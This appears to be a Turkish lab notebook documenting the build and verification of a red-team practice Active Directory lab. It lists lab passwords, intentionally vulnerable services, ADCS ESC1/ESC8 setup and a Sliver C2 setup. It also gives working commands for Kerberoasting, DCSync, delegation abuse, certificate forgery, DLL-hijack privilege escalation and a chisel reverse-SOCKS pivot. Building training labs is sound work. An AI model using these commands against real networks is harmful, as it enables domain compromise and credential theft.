# Advanced lab kurulumu ve doğrulama

1 Ocak 2027'de labın advanced kısmını bitirdim. Öncesinde DC, Win11, Kali, DCSync, ACL zinciri, `VulnSvc`, `svc_legacy` ve DC'de WinRM vardı. Bu turda ADCS, constrained delegation, RBCD, JEA, C2, initial access dosyaları, iç segment ve araç setleri eklendi.

VM'ler: Kali `10.0.2.3`, WinServer25 `10.0.2.4` ve `10.10.0.4`, Win11 `10.0.2.5` ve `10.10.0.5`. Üçü de çalışıyor.

Scriptler `advanced-setup/` altında.

## Hesaplar

Win11'de domain admin olarak `LAB\Administrator` / `Password123!` var. Console'da genelde Administrator oturumu açık kalıyor; kilitlendiyse bu parolayı gir. Yerel hesap `WIN11\vboxuser` / `Vboxuser2026!`, Administrators grubunda. Normal domain kullanıcısı `LAB\test.user` / `Password123!`.

WinServer25'te `LAB\Administrator` / `Password123!` kullanılıyor. Yerel Administrator hesabı devre dışı olabilir.

Kali'de kullanıcı `ybserin`, sudo şifresiz. Host'tan SSH:

```powershell
ssh -i C:\Users\cool\.ssh\opencode_kali_ed25519 -p 2223 ybserin@127.0.0.1
```

Port `2223` NAT1 üzerinden Kali'nin 22 portuna gidiyor.

AD hesapları:

| Hesap | Parola | Not |
|---|---|---|
| `LAB\Administrator` | `Password123!` | Domain Admin |
| `LAB\test.user` | `Password123!` | Foothold kullanıcısı |
| `LAB\sec.user` | `Password123!` | SMB okuma testi |
| `LAB\svc_sql` | `Summer2026!` | SPN `MSSQLSvc/WIN-AHEKOF54CB1.lab.local:1433`, DCSync hakkı var |
| `LAB\svc_legacy` | `Legacy2026!` | AS-REP roastable, `DoesNotRequirePreAuth=True` |
| `LAB\helpdesk` | `Str0ng!Pass2026` | `test.user` üzerinde FULL CONTROL; `svc_sql` ve `WIN11$` üzerinde yetkisi var |
| `LAB\svc_web` | `Web2026!` | SPN `HTTP/intranet.lab.local`, `HTTP/portal.lab.local` |
| `LAB\svc_krb` | `Krb2026!` | SPN `HTTP/svc-krb.lab.local`, constrained delegation hedefi `cifs/http/host WIN11.lab.local`, protocol transition açık |
| `WS02$` | `Wsq2026!` | `OU=Workstations` altında saldırgan bilgisayar hesabı |

`ms-DS-MachineAccountQuota` değeri 10. `helpdesk` hesabına `WIN11$` üzerinde `GenericWrite` verildi. RBCD için `msDS-AllowedToActOnBehalfOfOtherIdentity` yazma yolu bu.

## AD ve WinServer tarafı

`svc_sql` üzerinde `Replicating Directory Changes` ve `Replicating Directory Changes All` var. ACL zinciri `test.user` → `helpdesk` → `svc_sql` şeklinde; `test.user` helpdesk üzerinde FULL CONTROL, `helpdesk` de svc_sql üzerinde FULL CONTROL sahibi.

`svc_krb` için `msDS-AllowedToDelegateTo` değerleri `cifs/WIN11.lab.local`, `http/WIN11.lab.local` ve `host/WIN11.lab.local`. `TrustedToAuthForDelegation` açık.

RBCD tarafında `helpdesk` üzerinden `WIN11$` nesnesine yazılabiliyor. `WS02$` bilinen parolayla önceden oluşturuldu.

DNS'te `portal`, `files`, `c2`, `intranet` ve `svc-krb` kayıtları `10.0.2.3` adresine gidiyor. SMB signing kapalı, relay pratiği için `RequireSecuritySignature=False`.

DC'de 5985 ve 5986 portlarına `10.0.2.3` kaynağından gelen bağlantılar firewall ile bloklu. Kali'den DC WinRM'e gidilemiyor, Win11 üzerinden gidilebiliyor.

JEA endpoint'i `JEA-Helpdesk`. Ayarları:

- Session türü `RestrictedRemoteServer`, dil modu `NoLanguage`, `RunAsVirtualAccount` açık.
- Transcript dizini `C:\ProgramData\JEA\Transcripts`.
- Rol dosyası `C:\Program Files\WindowsPowerShell\Modules\JEA-Helpdesk\RoleCapabilities\Helpdesk.psrc`.
- `LAB\test.user` bağlanabiliyor.
- İzinli cmdletler: `Get-ADUser`, `Get-ADComputer`, `Get-ADGroup`, `Get-ADGroupMember`, `Get-ADOrganizationalUnit`, `Get-ADDomain`, `Get-Service`, `Get-Process`, `Get-Date`, `Get-Command`, `Get-Help`, `Select-Object`, `Where-Object`, `Format-Table`, `Format-List`, `Out-String`, `Measure-Object`.
- Session açılıyor, `Remove-ADUser` reddediliyor.

## ADCS

CA adı `LAB-CA`. Enterprise Root CA, RSA 2048, SHA256, 5 yıl geçerli. `CertSvc` servisi çalışıyor.

Web Enrollment, IIS `Default Web Site` altında `/CertSrv` uygulaması olarak duruyor. `DefaultAppPool` çalışıyor. Windows Authentication açık, Anonymous kapalı. ESC8 HTTP relay için bilerek `sslFlags=None` bıraktım. `http://10.0.2.4/certsrv/` adresi 401 ve `WWW-Authenticate: Negotiate, NTLM` dönüyor.

`User` şablonunda `msPKI-Certificate-Name-Flag=1` ayarlı, yani Enrollee Supplies Subject açık. Şablon CA'da yayınlandı. Certipy ile bakınca `User` şablonu ESC1 ve ESC15 olarak görünüyor, `Domain Users` enroll edebiliyor.

Örnek istek:

```bash
certipy-ad req -u test.user@lab.local -p 'Password123!' -ca LAB-CA -template User \
  -upn administrator@lab.local -dc-ip 10.0.2.4 -ldap-scheme ldap
```

Certipy varsayılan olarak LDAPS dener. DC'nin self-signed sertifikasında `ssl wrapping` hatası verdiği için `-ldap-scheme ldap` kullanmak gerekiyor. LDAP signing zorunlu olduğu için düz `ldapsearch` bağlantısı da hata verir, bu normal.

## Win11 saldırı yüzeyi

| Bileşen | Ayar | Nasıl kullanılıyor |
|---|---|---|
| `VulnSvc` | `C:\ProgramData\VulnSvc\svc.exe`, LocalSystem | `test.user` binary'yi değiştirir, servis başlayınca SYSTEM olur |
| `VulnImpSvc` | `C:\ProgramData\VulnImpSvc\svc.exe`, LocalService, AU tam yetkili | Binary değiştirilir ve servis başlatılır. LocalService üzerinden `SeImpersonatePrivilege` gelir; PrintSpoofer veya GodPotato ile SYSTEM'e çıkılır |
| `WeakConfigSvc` | `C:\ProgramData\WeakSvc\svc.exe`, LocalSystem, AU tam yetkili | `sc config WeakConfigSvc binPath= ...` ve `sc start` ile SYSTEM |
| `VulnUnquoted` | `C:\VulnApp\legit svc.exe`, LocalSystem, tırnaksız yol | `C:\VulnApp` yazılabilir. `C:\VulnApp\legit.exe` bırakılıp servis başlatılınca SYSTEM |
| `VulnBackupTask` | SYSTEM görevi, 5 dakikada bir `powershell.exe -File C:\ProgramData\VulnTask\run.ps1` | `run.ps1` değiştirilir; `marker.txt` ile çalıştığı doğrulandı |
| `VulnDllTask` | SYSTEM görevi, 5 dakikada bir `C:\Program Files\VulnDll\app.exe` | Çalışma dizini `C:\ProgramData\VulnDll`, `test.user` yazabilir. `app.exe` buradan `helper.dll` yüklüyor. Native DLL bırakılınca SYSTEM olur |

Diğer değişiklikler:

- WinRM Running ve Automatic. RDP açık: `fDenyTSConnections=0`, `TermService` Running.
- Firewall'da `10.0.2.0/24` için TCP 135, 445, 3389, 5985 ve 49152-65535 ile ICMPv4 Echo izinli.
- `LAB\test.user`, yerel `Remote Desktop Users` grubunda.
- `CachedLogonsCount=10`. SMB server ve client signing kapalı.
- `C:\Temp` altında Authenticated Users Modify yetkisi var; SRP testleri için.
- Defender gerçek zamanlı koruması açık. SRP tarafında `DefaultLevel=0`, `PolicyScope=0`, `TransparentEnabled=1`.
- `LAB\Administrator` console oturumu açık; LSASS'te DA oturumu pratiği için.
- `C:\Shares\LabShare\Onboarding` içinde iki dosya var: `Onboarding_Form.hta` ve `Invoice_Q1_2027.lnk`. İkisi de zararsız marker çalıştırıyor. Gerçek saldırıda yerine Sliver payload konabilir.

## Kali tarafı

`/etc/hosts` içinde `portal`, `files`, `c2`, `intranet` ve `svc-krb` isimleri `10.0.2.3` adresine gidiyor. `WIN-AHEKOF54CB1.lab.local` `10.0.2.4`, `Win11.lab.local` `10.0.2.5` olarak yazılı.

Nginx çalışıyor:

- `http://portal.lab.local/` ve `intranet.lab.local` portali `/opt/crteamer/www/portal/index.html` dosyasından açıyor.
- `http://files.lab.local/` dizini `/opt/crteamer/www/files/` altında. `lnk-test.ps1`, `Onboarding_Form.hta` ve araçlar burada.
- Stream modülü 443 portunu dinliyor. `c2.lab.local` SNI değerini `127.0.0.1:8443` adresine, diğerlerini kapalı porta gönderiyor.

Sliver systemd üzerinde `/root/sliver-server daemon` olarak çalışıyor. Client config dosyası `/home/ybserin/.sliver-client/configs/ybserin_127.0.0.1.cfg`. HTTPS listener `127.0.0.1:8443` üzerinde ve domain `c2.lab.local`. tmux oturumu `sliver-console`. Nginx 443 üzerinden SNI ile Sliver'a TLS bağlantısı doğrulandı; sertifika `CN=c2.lab.local`.

Listener düşerse:

```bash
tmux new -s sliver-console
sliver --config ~/.sliver-client/configs/ybserin_127.0.0.1.cfg console
# console içinde:
https --lhost 127.0.0.1 --lport 8443 --domain c2.lab.local
```

Kurulu araçlar: `certipy-ad`, `responder`, impacket araçları, `nxc`, `evil-winrm`, `bloodhound-python`, `chisel`, `msfvenom`, `hashcat`, `john`.

Windows araçları `/opt/crteamer/tools/windows` altında: `Rubeus.exe`, `Seatbelt.exe`, `Certify.exe`, `SharpHound.exe`, `SharpUp.exe`, `PowerView.ps1`, `mimikatz.exe`, `chisel.exe`, `PrintSpoofer64.exe`. HTTP'den `http://files.lab.local/tools/` adresinden alınabiliyor.

Kelime listeleri `/opt/crteamer/wordlists/lab-passwords.txt` ve `lab-users.txt`. `/opt/crteamer/{payloads,loot,notes,www,tools}` dizinleri açıldı.

## İç segment, flaglar ve loglar

`LAB-INT` internal ağı `10.10.0.0/24`. WinServer25 ikinci NIC'i `10.10.0.4`, Win11 ikinci NIC'i `10.10.0.5`. Win11 iki ağa da bağlı olduğu için pivot görevi görüyor.

WinServer25 üzerinde IIS sitesi `InternalMgmt` sadece `10.10.0.4:8080` dinliyor. `secret.txt` flag içeriyor. Firewall 8080 portunu yalnızca `10.10.0.0/24` ağına açıyor. Kali'nin bu ağa rotası yok.

Chisel pivotu çalışıyor:

```bash
# Kali
chisel server --reverse --socks5 -p 8081
# Win11
chisel.exe client 10.0.2.3:8081 R:socks
# Kali
curl --socks5-hostname 127.0.0.1:1080 http://10.10.0.4:8080/secret.txt
```

Flaglar:

| Flag | Yer |
|---|---|
| `FLAG{foothold_test_user_1a2b}` | Win11 `C:\Users\Public\Documents\flags\flag1_foothold.txt`, `test.user` okuyabilir |
| `FLAG{local_system_via_win11_privesc_7c4e}` | Win11 `C:\Windows\System32\config\flag_system.txt`, SYSTEM veya Administrators gerekir |
| `FLAG{domain_admin_dcsync_3b9a}` | WinServer25 `C:\Users\Administrator\Desktop\flag_da.txt`, Administrators veya SYSTEM gerekir |
| `FLAG{internal_segment_pivot_5f2d}` | `http://10.10.0.4:8080/secret.txt`, sadece pivot ile |

Win11'de PowerShell ScriptBlockLogging ve transcription açık. Transcript dizini `C:\PSLogs`.

Servis başlangıç ayarlarını sonradan düzelttim. `VulnSvc` ve `VulnUnquoted` `DEMAND_START` oldu; boot sırasında SCM 45 saniye zaman aşımına takılmasınlar diye. `VulnSvc` servis DACL'inde Authenticated Users tam yetkili. `WinRM` `AUTO_START` ve boot sonrası 5985 portu açık geliyor.

## Doğrulama notları

- `nxc smb 10.0.2.4 -u test.user -p 'Password123!' -d LAB --shares`: giriş başarılı. `LabShare` READ/WRITE, `IPC$`, `NETLOGON`, `SYSVOL` görünüyor.
- `impacket-GetNPUsers lab.local/svc_legacy -no-pass -dc-ip 10.0.2.4 -request`: AS-REP hash alındı.
- `impacket-GetUserSPNs lab.local/test.user:'Password123!' -dc-ip 10.0.2.4 -request`: `svc_sql`, `svc_web` ve `svc_krb` listelendi.
- `nxc winrm 10.0.2.5 -u Administrator -p 'Password123!' -d LAB -x whoami`: `Pwn3d!`, çıktı `lab\administrator`.
- Win11'den DC'ye `Invoke-Command` çalıştı: `WIN-AHEKOF54CB1 | lab\administrator`.
- Kali'den DC 5985 bloklu. Kali'den Win11 üzerinde 5985, 3389, 445 ve 135 açık.
- JEA'da `test.user` ile `JEA-Helpdesk` session açıldı, `Remove-ADUser` reddedildi.
- Certipy `find -ldap-scheme ldap -vulnerable -stdout`: `User` şablonu ESC1 ve ESC15, `Domain Users` enroll edebiliyor.
- `http://10.0.2.4/certsrv/`: 401, `Negotiate, NTLM`.
- Sliver HTTPS listener ve Nginx 443 SNI TLS el sıkışması başarılı.
- Sliver ile uçtan uca beacon açıldı. `generate --http c2.lab.local:443 --os windows --arch amd64` yaklaşık 3 dakika 37 saniye sürdü. Win11'de çalıştırınca Nginx 443 üzerinden `TYPICAL_WORM` oturumu geldi. Kaynak adresi `127.0.0.1:47450`, makine Win11. Test implantını sildim; örnek implant `/opt/crteamer/www/files/sliver_test.exe` olarak duruyor.
- `VulnDllTask`: `helper_test.dll` dosyasını `C:\ProgramData\VulnDll\helper.dll` olarak koydum ve görevi tetikledim. `C:\Users\Public\dll_executed.txt` dosyasının sahibi `NT AUTHORITY\SYSTEM` çıktı. DLL'i sonra temizledim.
- `VulnImpSvc`: test payload servis olarak çalıştı. `C:\Users\Public\imp_whoami.txt` içinde `nt authority\local service` ve `SeImpersonatePrivilege Enabled` vardı. PrintSpoofer64 Defender imzasına takıldı. LocalService'den SYSTEM'e geçiş için aracı değiştirmek veya kendin derlemek gerekiyor.
- Constrained delegation: `impacket-getST -spn cifs/WIN11.lab.local -impersonate Administrator 'lab.local/svc_krb:Krb2026!'` çalıştı, `Administrator@cifs_WIN11.lab.local@LAB.LOCAL.ccache` oluştu.
- RBCD: `WIN11$` üzerinde `msDS-AllowedToActOnBehalfOfOtherIdentity` değeri `WS02$` gösteriyor. `impacket-getST ... 'lab.local/WS02$:Wsq2026!'` ccache üretti.
- ESC1: `certipy req` ile `-upn administrator@lab.local -sid S-1-5-21-...-500` kullanıp `administrator.pfx` aldım. `certipy auth` TGT döndürdü ama unPAC adımında `ciphertext integrity failure` verdi. PKINIT için SID ekli sertifika gerekiyor.
- LSASS: Win11'de `RunAsPPL=2`. `comsvcs.dll MiniDump` erişimi engellendi. Standart dump için `RunAsPPL=0` ve reboot gerekiyor. Bu ayar process protection bypass pratiği için gerçek bir engel.
- Chisel: Windows amd64 binary `/opt/crteamer/www/files/chisel.exe` ve `/opt/crteamer/tools/windows/chisel.exe` altında duruyor. SOCKS pivotu uçtan uca çalıştı.
- DCSync: `impacket-secretsdump 'lab.local/svc_sql:Summer2026!@10.0.2.4' -just-dc-user Administrator` çalıştı, 32 karakterlik NT hash döndü. Aynı hash ile Kali'den `wmiexec` denemesi timeout verdi. PTH veya WinRM için Win11 pivotu ya da başka bir lateral araç gerekiyor.
- İç segment: Win11'den `http://10.10.0.4:8080/secret.txt` flag döndü. Kali'den doğrudan erişim timeout. Chisel SOCKS üzerinden `127.0.0.1:1080` ile flag alındı.
- Flag dosyaları yerinde. ACL'lerde `flag1` dışındakiler admin veya SYSTEM'e kapalı.
- WinRM boot sonrası otomatik Running. Kali'den 5985 açık.
- `VulnBackupTask` SYSTEM olarak çalıştı, `C:\ProgramData\VulnTask\marker.txt` oluştu.
- LabShare Onboarding: `Onboarding_Form.hta` 245 byte, `Invoice_Q1_2027.lnk` 2335 byte. `test.user` SMB ile erişebiliyor.

Snapshot'lar:

| VM | Snapshot | UUID |
|---|---|---|
| Kali | `advanced-lab-v4` | `22ab05af-6331-4a2c-9038-8a7454184d33` |
| WinServer25 | `advanced-lab-v3` | `6e26f5b6-235b-4f92-b491-007226916d74` |
| Win11 | `advanced-lab-v5` | `0f59e82f-b8de-4311-8283-a50a4accc762` |

Kali snapshot'ında araçlar HTTP'de. Win11 snapshot'ında WinRM auto ve `VulnSvc` weak ACL son hali var. Önerdiğim dönüş noktaları bunlar.

## Bilinen durumlar

1. Snapshotları VM'ler kapalıyken aldım. Daha önce `VBoxManage snapshot --live` denemesi VirtualBox 7.2'de `LiveSnapshotting` aşamasında takıldı, `.vbox-prev` ile toparladım. `--live` kullanma. Cold boot sonrası Kali healthcheck 13/13 geçti, Win11 WinRM açık geldi, WinServer internal flag erişilebilir.
2. Host'ta Kaspersky bir ara duraklatılmıştı. Host üzerindeki `.hta` denemelerini sildi. Lab dosyaları VM içinde, etkilenmiyor. Kaspersky açıkken host paylaşım klasörüne exploit binary koyma.
3. Web Enrollment'da `sslFlags=None` bilerek açık. ESC8 HTTP relay pratiği için. Sertleştirme adımında kapatılmalı.
4. `VulnDllTask` native `helper_test.dll` ile doğrulandı. Test dosyalarını sildim. Pratik yapmak için `C:\ProgramData\VulnDll\helper.dll` bırakmak yeterli.
5. Dört VM açıkken host boş RAM 2.3 GB'a düştü. `kali-cve-audit` kapandıktan sonra üç VM ile 8.8 GB boş kaldı. Aynı anda dört VM çalıştırma.
6. LNK ve HTA sadece marker çalıştırıyor. İçlerini C2 payload ile değiştirebilirsin. Host paylaşımında `.hta` veya `.lnk` tutma.
7. `sliver.service` açılışta geliyor. Reboot sonrası 8443 listener'ı kontrol ettim. Listener yoksa tmux ile console açıp `https` komutunu tekrar çalıştır.
8. Win11'de Windows Update bazen kapanmayı geciktiriyor. Güncelleme bitmeden VM'i zorla kapatma.
9. Eksik bıraktığım isteğe bağlı şeyler: BloodHound CE arayüzü ve veritabanı kurulu değil, toplayıcılar var. Win11 Pro'da AppLocker yok, SRP ve JEA kullanılıyor. Office veya `.docm` yok, HTA ve LNK var. Gerçek domain fronting yerine yerel Nginx SNI redirector var. gMSA, LAPS veya ikinci forest yok.
